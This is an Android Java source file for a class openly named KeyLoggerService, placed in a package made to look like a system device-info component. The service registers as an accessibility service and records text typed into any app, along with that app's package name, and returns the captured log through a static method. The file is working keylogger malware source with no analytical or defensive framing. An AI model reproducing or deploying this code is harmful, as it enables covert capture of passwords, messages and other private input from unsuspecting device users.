package com.system.deviceinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;

public class KeyLoggerService extends AccessibilityService {
    private static String keyLog = "";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            String text = event.getText().toString();
            String pkg = event.getPackageName().toString();
            keyLog += "[" + pkg + "] " + text + "\n";
        }
    }

    @Override
    public void onInterrupt() {}

    @Override
    protected void onServiceConnected() {
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        setServiceInfo(info);
    }

    public static String getKeyLog() {
        String log = keyLog;
        keyLog = "";
        return log;
    }
}
